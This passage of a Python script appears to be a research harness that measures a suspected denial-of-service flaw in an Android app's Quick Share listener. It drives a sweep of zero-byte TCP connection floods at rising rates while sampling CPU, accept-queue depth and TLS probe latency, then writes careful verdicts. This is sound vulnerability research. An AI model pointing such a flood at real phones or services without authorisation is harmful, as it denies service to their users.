    "served_rate": None, "drain_q0": None, "drain_s": None, "drain_complete": False,
}


def summarise_window(samples, phase, offered_rate, duration, probe_recs, notes):
    """Reduce one phase's per-second samples into a single summary row."""
    rows = [s for s in samples if s.get("phase") == phase]
    if not rows:
        row = dict(EMPTY_SUMMARY_ROW)
        row["phase"] = phase
        row["offered_rate"] = offered_rate
        row["duration_s"] = duration
        return row
    busiest = [r.get("top1_cpu_pct") for r in rows if r.get("top1_cpu_pct") is not None]
    proc = [r.get("proc_cpu_pct") for r in rows if r.get("proc_cpu_pct") is not None]
    over50 = [r.get("threads_over_50") for r in rows if r.get("threads_over_50") is not None]
    aq = [r.get("accept_queue") for r in rows if r.get("accept_queue") is not None]
    batt = [r.get("battery_raw") for r in rows if r.get("battery_raw") is not None]
    temp = [r.get("temp_max_c") for r in rows if r.get("temp_max_c") is not None]
    # Busiest thread name: the one that was top most often, which is the loop
    # we care about rather than whichever thread happened to peak once.
    names = {}
    for r in rows:
        n = r.get("top1_comm")
        if n:
            names[n] = names.get(n, 0) + 1
    busiest_comm = max(names.items(), key=lambda kv: kv[1])[0] if names else None

    accepted = sum(r.get("d_accepted") or 0 for r in rows)
    attempted = sum(r.get("d_attempted") or 0 for r in rows)
    refused = sum(r.get("d_refused") or 0 for r in rows)
    eof = sum(r.get("d_eof") or 0 for r in rows)
    timeouts = sum(r.get("d_timeout") or 0 for r in rows)
    neterr = sum(r.get("d_neterr") or 0 for r in rows)
    localerr = sum(r.get("d_localerr") or 0 for r in rows)

    # Latency of ANY response, a byte or a close. Both need the accept loop to
    # have reached us. See Prober.one_probe.
    fb = [p["first_byte_ms"] for p in probe_recs if p.get("first_byte_ms") is not None]
    resp = [p.get("response_ms") for p in probe_recs
            if p.get("response_ms") is not None]

    # How much of this window did the sampler actually see? On 10 August the
    # sampler died 14 s into the 16 conn/s step and wrote 5 rows for a 60 s
    # window. Dividing 5 seconds of counting by 60 seconds of clock produced an
    # "achieved rate" of 1.28 conn/s when the load had in fact delivered every
    # one of its 960 connections. That single artefact was one of the two
    # routes to the CONFIRMED verdict.
    covered = None
    if len(rows) >= 2:
        ts = [r.get("t_rel_s") for r in rows if r.get("t_rel_s") is not None]
        if len(ts) >= 2:
            covered = max(ts) - min(ts)
    coverage = (covered / duration) if (covered and duration) else None
    # Rate over the seconds we actually watched, not over the nominal window.
    rate_basis = covered if (covered and covered > 0) else duration
    row = dict(EMPTY_SUMMARY_ROW)
    row.update({
        "phase": phase,
        "offered_rate": offered_rate,
        "duration_s": duration,
        "samples": len(rows),
        "coverage": round(coverage, 3) if coverage is not None else None,
        "achieved_rate": (accepted / rate_basis) if rate_basis else None,
        "attempted": attempted,
        "accepted": accepted,
        "refused": refused,
        "eof": eof,
        "timeouts": timeouts,
        "neterr": neterr,
        "localerr": localerr,
        "busiest_cpu_pct": mean(busiest),
        "busiest_peak_pct": max(busiest) if busiest else None,
        "busiest_comm": busiest_comm,
        "proc_cpu_pct": mean(proc),
        "threads_over_50": mean(over50),
        "accept_queue_max": max(aq) if aq else None,
        "accept_queue_med": percentile(aq, 50) if aq else None,
        "accept_queue_end": aq[-1] if aq else None,
        "battery_mean": mean(batt),
        "temp_mean_c": mean(temp),
        "temp_max_c": max(temp) if temp else None,
        "probe_sent": len(probe_recs),
        "probe_ok": len(fb),
        "probe_timeout": sum(1 for p in probe_recs if p.get("outcome") == "timeout"),
        "probe_p50_ms": percentile(fb, 50),
        "probe_p95_ms": percentile(fb, 95),
        "probe_max_ms": max(fb) if fb else None,
        "probe_responded": len(resp),
        "probe_resp_p50_ms": percentile(resp, 50),
        "probe_resp_max_ms": max(resp) if resp else None,
        "recovery_s": None,
    })
    if coverage is not None and coverage < 0.8:
        notes.append("At %s conn/s the sampler only covered %.0f per cent of the "
                     "window, so every per-second figure in that row is from a "
                     "fraction of the step and must not be quoted."
                     % (offered_rate, 100 * coverage))
    if localerr:
        notes.append("At %s conn/s the laptop hit its own limits %d times "
                     "(file descriptors or in-flight cap). Treat that rate's achieved "
                     "figure as a lower bound." % (offered_rate, localerr))
    return row


def wait_with_countdown(seconds, label, stop_check=None):
    """Idle, printing a heartbeat every 10 s so the operator can see it lives."""
    end = time.monotonic() + seconds
    last = 0
    while True:
        remaining = end - time.monotonic()
        if remaining <= 0:
            break
        if stop_check and stop_check():
            return
        if time.monotonic() - last >= 10:
            print("    %s: %ds remaining" % (label, int(remaining)))
            last = time.monotonic()
        time.sleep(min(1.0, remaining))


def run_experiment(adb, args, info, listener, transport, outdir):
    """Baseline, then one load step per offered rate, sampling throughout."""
    notes = []
    csv_path = os.path.join(outdir, "samples.csv")
    csvw = CsvWriter(csv_path)

    pid = (info["pids"] or [None])[0]
    if pid is None:
        notes.append("No pid for the app at sweep start; per-thread CPU cannot be sampled.")
    stats = LoadStats()
    ai = transport.addrinfo()
    prober = Prober(ai, interval=args.probe_interval, timeout=args.probe_timeout)
    sampler = Sampler(adb, pid, listener["port"], info.get("battery_path"),
                      info.get("clk_tck") or CLK_TCK_FALLBACK, csvw, stats, prober,
                      hz=args.sample_hz, on_note=lambda s: (print("    ! " + s), notes.append(s)))

    summary_rows = []
    aborted = None

    try:
        # ---- Stage 4: baseline -------------------------------------------
        section("STAGE 4 of 6: BASELINE (%ds, no load)" % int(args.baseline))
        print("Establishing the idle profile: what does this process look like when")
        print("nobody is knocking? Everything measured later is relative to this.")
        sampler.phase = "baseline"
        sampler.offered_rate = 0
        prober.start()
        sampler.start()
        t_start = time.time()
        wait_with_countdown(args.baseline, "baseline", lambda: sampler.device_lost)
        if sampler.device_lost:
            raise DeviceLost("device stopped answering during the baseline")
        base_row = summarise_window(sampler.samples, "baseline", 0, args.baseline,
                                    prober.take(t_start), notes)
        base_row["achieved_rate"] = 0.0
        summary_rows.append(base_row)
        print("")
        print("  idle: busiest thread %s per cent (%s), process %s per cent, "
              "%s threads over 50 per cent"
              % (fmt(base_row["busiest_cpu_pct"]), base_row["busiest_comm"] or "?",
                 fmt(base_row["proc_cpu_pct"]), fmt(base_row["threads_over_50"])))
        print("  idle: battery %s, temperature %s degC"
              % (fmt(base_row["battery_mean"], "%.0f"), fmt(base_row["temp_mean_c"])))

        # ---- the probe has to be shown to work before the sweep is worth
        # running at all. This gate exists because of 10 August: the probe was
        # never answered once, at any load, including here at idle, and the run
        # still spent eleven minutes and then reported a denial of service on
        # the strength of it. If the instrument does not work when nothing is
        # wrong, nothing it says under load can be believed.
        base_probes = prober.take(t_start)
        responded = [p for p in base_probes if p.get("response_ms") is not None]
        outcomes = {}
        for p in base_probes:
            o = p.get("outcome") or "?"
            outcomes[o] = outcomes.get(o, 0) + 1
        print("")
        print("  probe check: %d probe(s) at idle, %d got a response, outcomes %s"
              % (len(base_probes), len(responded),
                 ", ".join("%s x%d" % (k, v) for k, v in sorted(outcomes.items()))
                 or "none"))
        # Over the adb tunnel a "closed" is ambiguous: when the phone side
        # cannot connect, adbd closes the laptop side, which is
        # indistinguishable from Mosey closing on us. So the probe only counts
        # as validated if the socket was actually there while it ran. At 17:33
        # on 10 August the gate passed on 14 closes taken while the listener
        # had already gone.
        lp = [r.get("listener_present") for r in sampler.samples
              if r.get("listener_present") is not None]
        # Three cases, not two. "The sampler saw it and then lost it" is a real
        # signal and still stops the run. "The sampler never saw it once" is
        # almost always the sampler's own eyesight, not the socket: the sampler
        # asks the phone's ordinary shell user for the socket list, and on many
        # phones that user is not allowed to see sockets it does not own, so
        # "not permitted" and "gone" come back looking identical. Stopping on
        # that killed the sweep 30 seconds in and blamed the phone, while the
        # falsifier had already proved the socket was there and the load
        # generator was connecting to it.
        ever_seen = any(lp)
        door_open = bool(lp) and (sum(1 for x in lp if x) / len(lp)) >= 0.5
        if not door_open and not ever_seen:
            note = ("The sampler could not see the listening socket at any point during "
                    "the baseline, so the accept-queue columns will be blank. This is a "
                    "permissions limit on the phone's shell user, not evidence that the "
                    "socket is gone: the falsifier found it and the load path reaches it.")
            notes.append(note)
            print("")
            hr("-")
            print("NOTE. The sampler never saw the listening socket, not once.")
            hr("-")
            print("")
            print("The accept-queue columns in samples.csv will be blank for the whole")
            print("run. Everything else, CPU per thread, battery, temperature and the")
            print("connection counters, is unaffected.")
            print("")
            print("This is almost always the phone refusing to show the socket list to")
            print("the ordinary shell user rather than the socket being absent. The run")
            print("is CONTINUING, because the falsifier already proved the socket is")
            print("there, and the socket is re-checked before every rate, so the sweep")
            print("will still stop itself if the socket genuinely disappears.")
            print("")
        elif not door_open:
            print("")
            hr("=")
            print("STOPPING. The listening socket went away during the baseline.")
            hr("=")
            print("")
            print("It was there when we checked a moment ago and it is not there")
            print("now. That is the behaviour we saw all afternoon: the door opens")
            print("and shuts on its own and takes a different port number each")
            print("time, so there is nothing steady to load.")
            print("")
            print("Run door.py instead. It answers what makes the door open and how")
            print("long it stays open, which has to be settled before another sweep")
            print("is worth anyone's time.")
            print("")
            raise ProbeUnusable("listener gone during the baseline")
        if base_probes and not responded:
            print("")
            hr("=")
            print("STOPPING. The probe never got a response from an IDLE app.")
            hr("=")
            print("")
            print("The probe is the only instrument that can show a real client being")
            print("denied service. If it gets nothing back when the app is doing nothing,")
            print("then it would also get nothing back under load, and the run could not")
            print("tell the two apart. That is exactly what happened on 10 August, and")
            print("the run reported a denial of service that it had not measured.")
            print("")
            print("Outcomes seen: %s"
                  % ", ".join("%s x%d" % (k, v) for k, v in sorted(outcomes.items())))
            print("")
            print("Most likely causes, in order:")
            print("  * the listener speaks something other than plain TLS on this port,")
            print("    so it closes anything it does not recognise;")
            print("  * receiving was switched off between the socket check and now;")
            print("  * the port belongs to a different component than we think.")
            print("")
            print("Nothing was loaded. Retain this folder as it is and attach "
                  "it to the run record.")
            raise ProbeUnusable("probe unanswered at idle")

        # ---- Stage 5: the sweep -------------------------------------------
        section("STAGE 5 of 6: LOAD SWEEP")
        print("For each offered rate: open TCP connections to port %d, send NO bytes,"
              % listener["port"])
        print("close immediately, for %ds. Then idle %ds so the phone recovers."
              % (int(args.duration), int(args.recovery)))
        print("Sending no bytes is the point: if the phone still falls over, the cost")
        print("is per connection and cannot depend on payload size.")
        print("")

        for idx, rate in enumerate(args.rates):
            if sampler.device_lost:
                raise DeviceLost("device stopped answering before the %s conn/s step" % rate)

            # The port can change if the app restarts or receiving is toggled.
            # Re-check before every step rather than trusting a stale number.
            recheck = find_listener(adb, args.package, find_pids(adb, args.package))
            if recheck["found"] and recheck["port"] != listener["port"]:
                notes.append("Listening port changed from %d to %d before the %s conn/s step; "
                             "the app restarted or receiving was toggled."
                             % (listener["port"], recheck["port"], rate))
                print("    ! Port changed: %d -> %d. Re-establishing the transport."
                      % (listener["port"], recheck["port"]))
                listener = recheck
                transport.close()
                new_t = setup_transport(adb, listener["port"], args.transport, args.target)
                if not new_t:
                    raise DeviceLost("could not re-establish a path to the new port")
                transport = new_t
                ai = transport.addrinfo()
                prober.addrinfo = ai
                sampler.port = listener["port"]
            elif not recheck["found"]:
                notes.append("The listening socket disappeared before the %s conn/s step. "
                             "Receiving was probably switched off, or the app was killed."
                             % rate)
                print("    ! The listening socket has gone. Stopping the sweep here.")
                aborted = "listener disappeared at %s conn/s" % rate
                break

            new_pids = find_pids(adb, args.package)
            if new_pids and pid not in new_pids:
                notes.append("The app's pid changed from %s to %s during the run. It restarted, "
                             "which under this load is itself a finding worth reporting."
                             % (pid, new_pids[0]))
                print("    ! pid changed %s -> %s (the app restarted). Following the new pid."
                      % (pid, new_pids[0]))
                pid = new_pids[0]
                sampler.pid = pid
                sampler._prev_tasks = None
                sampler._prev_proc = None

            phase = "rate_%s" % rate
            print("")
            hr("-")
            print("  Offering %s connection(s) per second for %ds  (step %d of %d)"
                  % (rate, int(args.duration), idx + 1, len(args.rates)))
            hr("-")
            sampler.phase = phase
            sampler.offered_rate = rate
            t_step = time.time()
            gen = LoadGenerator(ai, rate, args.duration, stats,
                                connect_timeout=args.connect_timeout,
                                eof_grace=args.eof_grace,
                                max_inflight=args.max_inflight)
            gen.start()
            wait_with_countdown(args.duration, "  %s conn/s" % rate,
                                lambda: sampler.device_lost)
            gen.stop()
            gen.join(timeout=args.connect_timeout + 5)
            if gen.fatal:
                notes.append("Load generator error at %s conn/s: %s" % (rate, gen.fatal))
                print("    ! load generator error: %s" % gen.fatal)

            row = summarise_window(sampler.samples, phase, rate, args.duration,
                                   prober.take(t_step), notes)
            print("  achieved %s conn/s | busiest thread %s%% (%s) | process %s%% | "
                  "threads>50%%: %s"
                  % (fmt(row["achieved_rate"], "%.2f"), fmt(row["busiest_cpu_pct"]),
                     row["busiest_comm"] or "?", fmt(row["proc_cpu_pct"]),
                     fmt(row["threads_over_50"])))
            print("  accepted %d, refused %d, closed-immediately %d, timed out %d, "
                  "attempted %d" % (row["accepted"], row["refused"], row["eof"],
                                    row["timeouts"], row["attempted"]))
            print("  accept queue peaked at %s (backlog limit %s)"
                  % (fmt(row["accept_queue_max"], "%.0f"),
                     fmt(listener.get("backlog"), "%s")))
            print("  polite TLS probe: %d sent, %d answered, %d timed out, median %s ms"
                  % (row["probe_sent"], row["probe_ok"], row["probe_timeout"],
                     fmt(row["probe_p50_ms"], "%.0f")))

            # ---- recovery: let the phone cool down, and meanwhile measure the
            # accept queue draining, which is the honest service rate --------
            recover_phase = "recover_%s" % rate
            sampler.phase = recover_phase
            sampler.offered_rate = 0
            print("  recovering for %ds..." % int(args.recovery))
            t_rec = time.time()
            wait_with_countdown(args.recovery, "  recovery",
                                lambda: sampler.device_lost)
            rec = prober.take(t_rec)
            first_ok = next((p for p in rec if p.get("first_byte_ms") is not None), None)
            if first_ok:
                row["recovery_s"] = first_ok["t"] - t_rec
                print("  first successful probe %.1fs after the load stopped"
                      % row["recovery_s"])
            elif rec:
                print("  the app did NOT answer a single probe during the whole "
                      "%ds recovery window" % int(args.recovery))

            rec_samples = [s for s in sampler.samples if s.get("phase") == recover_phase]
            served, q0, drain_s, drain_done = estimate_service_rate(
                [s for s in sampler.samples if s.get("phase") == phase],
                rec_samples,
                # The probe keeps arriving during the drain and is served too,
                # so its rate is added back in rather than silently lost.
                extra_arrival_rate=(1.0 / args.probe_interval
                                    if args.probe_interval else 0.0))
            row["served_rate"] = served
            row["drain_q0"] = q0
            row["drain_s"] = drain_s
            row["drain_complete"] = drain_done
            if served is not None:
                print("  service rate measured from the accept queue draining: "
                      "%.2f conn/s (%d queued, %.1fs of draining, %s)"
                      % (served, q0, drain_s,
                         "queue emptied" if drain_done
                         else "queue not empty yet, so a lower bound"))
            elif q0:
                q_end = next((s["accept_queue"] for s in reversed(rec_samples)
                              if s.get("accept_queue") is not None), None)
                print("  accept queue went from %d at load stop to %s after %ds of "
                      "recovery: too little movement to measure a rate"
                      % (q0, q_end, int(args.recovery)))
            summary_rows.append(row)

    except ProbeUnusable as exc:
        aborted = "probe unusable: %s" % exc
        notes.append("Run stopped before any load was offered: the probe got no "
                     "response from an idle app, so it could not have shown a "
                     "denial of service under load either.")
    except DeviceLost as exc:
        aborted = "device lost: %s" % exc
        notes.append("Run stopped early: %s" % aborted)
        print("")
        print("!! The phone stopped answering: %s" % exc)
        print("!! Everything measured up to this point has been kept and written out.")
    except KeyboardInterrupt:
        aborted = "interrupted by the operator (Ctrl-C)"
        notes.append(aborted)
        print("")
        print("!! Interrupted. Writing out what has been measured so far.")
    finally:
        try:
            sampler.stop()
            sampler.join(timeout=10)
        except Exception:
            pass
        try:
            prober.stop()
            prober.join(timeout=args.probe_timeout + 2)
        except Exception:
            pass
        csvw.close()

    return summary_rows, notes, aborted, csv_path


# ---------------------------------------------------------------------------
# Stage 6: write everything out.
# ---------------------------------------------------------------------------


def write_outputs(outdir, info, listener, transport, args, summary_rows, notes,
                  aborted, dry_run=False, stop_kind=None, stop_reason=None):
    """Write summary_table.txt and conclusion.txt, and return the one-line result.

    stop_kind says WHY the run ended early, if it did, because "we never got
    off the ground" and "we got off the ground and the premise was wrong" are
    completely different results and must not be reported with the same words:
      None         the sweep ran
      "preflight"  no adb, no device, wrong number of devices, app not installed
      "falsified"  device fine, but nothing was listening
      "transport"  device fine, socket found, but no path from laptop to port
    """
    load_rows = [r for r in summary_rows if r.get("phase", "").startswith("rate_")]
    base_rows = [r for r in summary_rows if r.get("phase") == "baseline"]
    cores = info.get("cores") if info else None

    header = []
    header.append("MOSEY ACCEPT-PATH DENIAL OF SERVICE: RESULTS")
    header.append("=" * 78)
    header.append("")
    header.append("Run started      : %s" % args.started_iso)
    header.append("Script           : %s" % os.path.abspath(__file__))
    header.append("Command line     : %s" % " ".join(sys.argv))
    header.append("")
    if info:
        header.append("DEVICE UNDER TEST")
        header.append("  model            : %s %s" % (info.get("manufacturer", "?"),
                                                      info.get("model", "?")))
        header.append("  android          : %s (API %s), %s" % (info.get("android_release"),
                                                                info.get("sdk"),
                                                                info.get("abi")))
        header.append("  build fingerprint: %s" % info.get("fingerprint"))
        header.append("  security patch   : %s" % info.get("security_patch"))
        header.append("  cores            : %s   CLK_TCK: %s" % (info.get("cores"),
                                                                 info.get("clk_tck")))
        header.append("  root available   : %s" % ("yes" if info.get("root") else "no"))
        header.append("")
        header.append("APPLICATION UNDER TEST")
        header.append("  package          : %s" % info.get("package"))
        header.append("  versionCode      : %s" % info.get("version_code"))
        header.append("  versionName      : %s" % info.get("version_name"))
        header.append("  uid / pids       : %s / %s" % (info.get("uid"), info.get("pids")))
        header.append("")
    if stop_kind == "preflight":
        header.append("PREFLIGHT FAILED, SO NOTHING WAS MEASURED")
        header.append("  reason           : %s" % stop_reason)
        header.append("")
    header.append("LISTENING SOCKET (the falsifier)")
    if stop_kind == "preflight":
        header.append("  not reached: preflight stopped the run first.")
    elif listener and listener.get("found"):
        header.append("  port             : %s" % listener.get("port"))
        header.append("  bound to         : %s" % (
            "WILDCARD, every interface" if listener.get("wildcard") is True
            else ("a specific interface address" if listener.get("wildcard") is False
                  else "unknown")))
        header.append("  attribution      : %s" % listener.get("method"))
        header.append("  backlog limit    : %s" % listener.get("backlog"))
    else:
        header.append("  NONE FOUND. %s" % (stop_reason or
                                            "Nothing was listening for this package."))
    header.append("")
    if transport:
        header.append("LOAD PATH")
        header.append("  transport        : %s (%s)" % (transport.kind, transport.caveat))
        header.append("  laptop endpoint  : %s:%s" % (transport.host, transport.port))
        header.append("")
    header.append("PARAMETERS")
    header.append("  offered rates    : %s conn/s" % ", ".join(str(r) for r in args.rates))
    header.append("  time per rate    : %.0f s      recovery between rates: %.0f s"
                  % (args.duration, args.recovery))
    header.append("  baseline         : %.0f s      sampling: %.1f Hz"
                  % (args.baseline, args.sample_hz))
    header.append("  connect timeout  : %.1f s      probe every %.1f s, timeout %.1f s"
                  % (args.connect_timeout, args.probe_interval, args.probe_timeout))
    header.append("  payload sent     : ZERO bytes per connection, by design")
    header.append("")

    body = []
    if stop_kind == "preflight":
        body.append("STOPPED BEFORE THE EXPERIMENT COULD START. %s" % stop_reason)
        body.append("")
        body.append("Nothing about Mosey was tested. This says something about the setup on")
        body.append("this laptop or this phone, and nothing at all about the application.")
        body.append("")
    elif dry_run:
        body.append("DRY RUN. Preflight and the falsifier ran; no load was offered and no")
        body.append("CPU sweep was performed. Rerun without --dry-run for the experiment.")
        body.append("")
    elif stop_kind == "transport":
        # The header above has just printed the port the socket was found on, so
        # "stopped at the falsifier" would contradict it. The falsifier passed;
        # what failed was the path from this laptop to that port.
        body.append("STOPPED BEFORE ANY LOAD COULD BE OFFERED. %s" % stop_reason)
        body.append("")
        body.append("The listening socket was found. Nothing could be sent to it from this")
        body.append("laptop, so no rate was ever offered and nothing about Mosey was tested.")
        body.append("")
    elif stop_kind:
        body.append("STOPPED AT THE FALSIFIER. %s" % stop_reason)
        body.append("")
    else:
        body.append("SUMMARY TABLE, one row per offered rate")
        body.append("-" * 78)
        body.append("")
        table_rows = []
        for r in base_rows:
            rr = dict(r)
            rr["offered_rate"] = 0
            table_rows.append(rr)
        table_rows.extend(load_rows)
        body.append(format_summary_table(table_rows))
        body.append("")
        body.append("  The first row, offered 0, is the idle baseline.")
        body.append("  'busiest thread' is the thread name (comm, 15 characters as the")
        body.append("  kernel truncates it) that was the top CPU consumer most often.")
        body.append("  CPU per cent is per cent of ONE core: 100 means one core saturated.")
        body.append("  A per-thread figure a little above 100 is sampling jitter, not")
        body.append("  parallelism: one thread cannot use more than one core.")
        body.append("  A process with %s cores could reach %s per cent if it were parallel."
                    % (cores or "?", 100 * (cores or 1)))
        body.append("  'acceptQ max' is the deepest the kernel's completed-but-not-yet-")
        body.append("  accepted queue got. A queue that fills while CPU sits in one thread")
        body.append("  is the fingerprint of head-of-line blocking.")
        body.append("")
        body.append("  IMPORTANT, read this before quoting the achieved rate. 'achieved' is")
        body.append("  the rate at which TCP connections completed. That is not the same as")
        body.append("  the rate the app served: the kernel finishes handshakes on the app's")
        body.append("  behalf and parks them in the accept queue, so this column keeps")
        body.append("  tracking 'offered' for a while after the app has stopped coping. The")
        body.append("  honest service rate is in the next table, measured by timing how fast")
        body.append("  the accept queue drains once the load stops. Quote that one.")
        body.append("  'battery raw' is the unconverted value from %s;"
                    % (info.get("battery_path") if info else "the battery sysfs node"))
        body.append("  on most devices that is microamps, negative while discharging.")
        body.append("  'temp' is the hottest thermal zone, in degrees Celsius.")
        body.append("")
        body.append("")
        body.append("SERVICE RATE, AND WHAT HAPPENED TO A WELL-BEHAVED CLIENT")
        body.append("-" * 78)
        body.append("")
        body.append(format_probe_table([r for r in table_rows]))
        body.append("")
        body.append("  'service' is the application's real accept throughput: the number of")
        body.append("  connections sitting in the accept queue when the load stopped, divided")
        body.append("  by the time the app took to clear them. Nothing else was arriving, so")
        body.append("  this is a clean measurement of how fast it can accept. Compare it with")
        body.append("  the %.2f conn/s predicted by %.2f s per RSA-2048 key."
                    % (PREDICTED_CAPACITY_CPS, KEYDROID_RSA2048_SECONDS))
        body.append("  A blank means nothing was queued (the app was keeping up) or the queue")
        body.append("  had still not cleared when the recovery window ended.")
        body.append("")
        body.append("  Every %.0f seconds a probe connects, sends a normal TLS ClientHello and"
                    % args.probe_interval)
        body.append("  waits up to %.0f s for the first byte back. That first byte cannot be"
                    % args.probe_timeout)
        body.append("  produced until Mosey's selector thread has actually got round to the")
        body.append("  connection, so this is service latency rather than TCP latency.")
        body.append("  'recovery' is how long after the load stopped before a probe was")
        body.append("  answered again. A blank means it was never answered in the whole")
        body.append("  %.0f second recovery window." % args.recovery)
        body.append("")
        body.append("")
        body.append("CONNECTION OUTCOMES PER RATE")
        body.append("-" * 78)
        body.append("")
        body.append("%8s %10s %10s %10s %10s %10s %10s"
                    % ("offered", "attempted", "accepted", "refused", "closed", "timedout", "localerr"))
        for r in load_rows:
            body.append("%8s %10d %10d %10d %10d %10d %10d"
                        % (r["offered_rate"], r.get("attempted", 0), r.get("accepted", 0),
                           r.get("refused", 0), r.get("eof", 0), r.get("timeouts", 0),
                           r.get("localerr", 0)))
        body.append("")
        body.append("  'closed' means the TCP connection was established and then shut by")
        body.append("  the far end within %.0f ms, without a byte being sent. That is too" % (EOF_FAST_S * 1000))
        body.append("  fast to have involved a %.2f s RSA keygen, so it is a refusal in" % KEYDROID_RSA2048_SECONDS)
        body.append("  disguise, and over the adb transport it is what a device-side refusal")
        body.append("  looks like. A connection closed later than that was serviced and is")
        body.append("  counted under 'accepted'.")
        body.append("  'localerr' counts times THIS LAPTOP was the bottleneck. If it is")
        body.append("  non-zero, the achieved rate at that step is a lower bound.")
        body.append("")

    # ---- conclusion --------------------------------------------------------
    if stop_kind == "preflight":
        verdict, knee, plateau = "NOT RUN", None, None
        conclusion = (
            "CONCLUSION\n==========\n\n"
            "The experiment did not run, so there is no result either way.\n\n"
            "Reason: %s\n\n"
            "This is a setup problem on the laptop or the phone, not a finding about\n"
            "Mosey. Fix the reason above and run the script again. The transcript in\n"
            "this directory says exactly what to do.\n" % stop_reason)
    elif stop_kind == "transport":
        verdict, knee, plateau = "NOT RUN", None, None
        conclusion = (
            "CONCLUSION\n==========\n\n"
            "A listening socket was found on port %s, but no load could be offered to\n"
            "it because there is no usable network path from this laptop to that port.\n\n"
            "Reason: %s\n\n"
            "Put the phone and the laptop on the same Wi-Fi network and rerun, or rerun\n"
            "with the default --transport auto so that adb forward over USB is used.\n"
            % ((listener or {}).get("port"), stop_reason))
    elif dry_run:
        verdict, knee, plateau = "DRY RUN", None, None
        conclusion = (
            "CONCLUSION\n==========\n\n"
            "This was a dry run: preflight and the falsifier only.\n\n"
            + ("A listening socket WAS found on port %s, %s. The experiment is worth\n"
               "running: rerun this script with no arguments.\n"
               % (listener.get("port"),
                  "bound to the wildcard address, so it is reachable from every interface"
                  if listener.get("wildcard") else "binding unknown")
               if (listener and listener.get("found")) else
               "NO listening socket was found, so there is nothing to attack on this\n"
               "build in its current state. Enable Quick Share receiving and try again.\n"))
    elif stop_kind:
        verdict, knee, plateau = "FALSIFIED", None, None
        conclusion = (
            "CONCLUSION\n==========\n\n"
            "The premise did not hold on this device, so the experiment was not run.\n\n"
            "%s\n\n"
            "Mosey only opens its listener while Quick Share receiving is switched on.\n"
            "If receiving was on and there was still no socket, that is a genuine and\n"
            "reportable negative: this build does not expose the accept path that the\n"
            "bytecode analysis of Lctn;->c and Lbqy;->b predicted. Keep the whole output\n"
            "directory back either way.\n" % stop_reason)
    else:
        verdict, knee, plateau, conclusion = derive_conclusion(load_rows, cores, notes)

    # A run that was cut short must never be reported as a clean negative. The
    # sweep did not finish, so "the signature was not observed" would be a
    # statement about the cable, not about the application.
    if aborted and verdict in ("NOT OBSERVED", "PARTIAL", "INSUFFICIENT DATA"):
        conclusion = (
            "WARNING: THIS RUN DID NOT FINISH\n"
            "================================\n\n"
            "%s\n\n"
            "The rates below the point of failure were measured and are reported, but\n"
            "the sweep never reached the top of its range. Do NOT read the verdict\n"
            "below as a negative result: an unfinished experiment says nothing either\n"
            "way. Fix the cause and run it again.\n\n" % aborted) + conclusion
        verdict = "INCOMPLETE"

    summary_text = "\n".join(header + body) + "\n" + conclusion
    if aborted:
        summary_text += ("\nRUN WAS CUT SHORT: %s\nThe rows above are everything that was "
                         "successfully measured.\n" % aborted)

    sum_path = os.path.join(outdir, "summary_table.txt")
    with open(sum_path, "w", encoding="utf-8") as fh:
        fh.write(summary_text)

    con_path = os.path.join(outdir, "conclusion.txt")
    with open(con_path, "w", encoding="utf-8") as fh:
        fh.write(conclusion)
        if aborted:
            fh.write("\nRUN WAS CUT SHORT: %s\n" % aborted)

    # ---- the single line a human reads at a glance -------------------------
    if dry_run and stop_kind:
        # Something stopped the run before or during the look for the listener,
        # so this line must not claim the listener was missing. It may simply
        # never have been looked for.
        one_line = ("DRY RUN NOT COMPLETED | %s | nothing was measured, "
                    "see conclusion.txt" % stop_reason)
    elif dry_run:
        one_line = ("DRY RUN | listener %s | nothing was attacked"
                    % ("found on port %s%s" % (listener.get("port"),
                                               ", wildcard bind" if listener.get("wildcard") else "")
                       if (listener and listener.get("found")) else "NOT FOUND"))
    elif stop_kind == "preflight":
        one_line = ("NOT RUN | %s | nothing was measured, see conclusion.txt" % stop_reason)
    elif stop_kind == "transport":
        one_line = ("NOT RUN | socket found on port %s but no path to it from this laptop | "
                    "see conclusion.txt" % (listener or {}).get("port"))
    elif stop_kind:
        one_line = "FALSIFIED | no listening socket for %s | experiment not run" % args.package
    else:
        busiest_peak = max([r.get("busiest_peak_pct") or 0 for r in load_rows] or [0])
        if verdict == "INCOMPLETE":
            one_line = ("INCOMPLETE: the run was cut short (%s) | %d of %d rates measured | "
                        "no verdict, rerun it"
                        % (aborted, len(load_rows), len(args.rates)))
        else:
            one_line = ("RESULT: head-of-line signature %s | knee %s conn/s | ceiling %s conn/s "
                        "(predicted %.1f) | busiest thread peaked %.0f%% of one core on %s cores"
                        % (verdict, fmt(knee, "%.0f", "none"), fmt(plateau, "%.1f", "n/a"),
                           PREDICTED_CAPACITY_CPS, busiest_peak, cores or "?"))
            if aborted:
                one_line += " | RUN CUT SHORT"
    return sum_path, con_path, one_line, verdict


def zip_outputs(outdir):
    """Zip the whole directory so that one file carries the entire run record."""
    zip_path = outdir.rstrip(os.sep) + ".zip"
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
        for root, _dirs, files in os.walk(outdir):
            for name in sorted(files):
                full = os.path.join(root, name)
                rel = os.path.relpath(full, os.path.dirname(outdir))
                zf.write(full, rel)
    return zip_path


# ---------------------------------------------------------------------------
# --self-test: unit tests against synthetic input. No phone, no network.
# ---------------------------------------------------------------------------


def _synth_stat(tid, comm, utime, stime, processor=3, nthreads=42, prefix=None):
    """Build a syntactically faithful /proc/<tid>/stat line.

    Fields 3 to 52 are filled with zeros and then the ones that matter are
    written at their real 1-based positions, so the test exercises the actual
    offsets rather than a convenient fiction.
    """
    rest = ["0"] * (52 - 2)      # fields 3..52
    rest[3 - 3] = "S"
    rest[14 - 3] = str(utime)
    rest[15 - 3] = str(stime)
    rest[20 - 3] = str(nthreads)
    rest[39 - 3] = str(processor)
    line = "%d (%s) %s" % (tid, comm, " ".join(rest))
    if prefix:
        line = "%s:%s" % (prefix, line)
    return line


def self_test():
    """Run every offline check, against synthetic input, with no handset.

    Twelve groups cover the /proc/<pid>/task/<tid>/stat and /proc/net/tcp
    parsers, the ``ss`` listening parser, socket attribution, the CPU
    percentage arithmetic, thermal parsing, the summary and probe table
    formatters, the service-rate estimator, the conclusion logic including the
    cases that must yield INSUFFICIENT DATA, the TLS ClientHello builder, the
    --target parser including bracketed IPv6 with a scope, the sampler's
    section splitting, and the Tee transcript capture.

    Returns:
        0 if every check passed, 1 otherwise, for use as a process exit
        status. Needs no handset, no network and no root.
    """
    print("Running built-in unit tests against synthetic input. No phone needed.")
    print("")
    failures = []

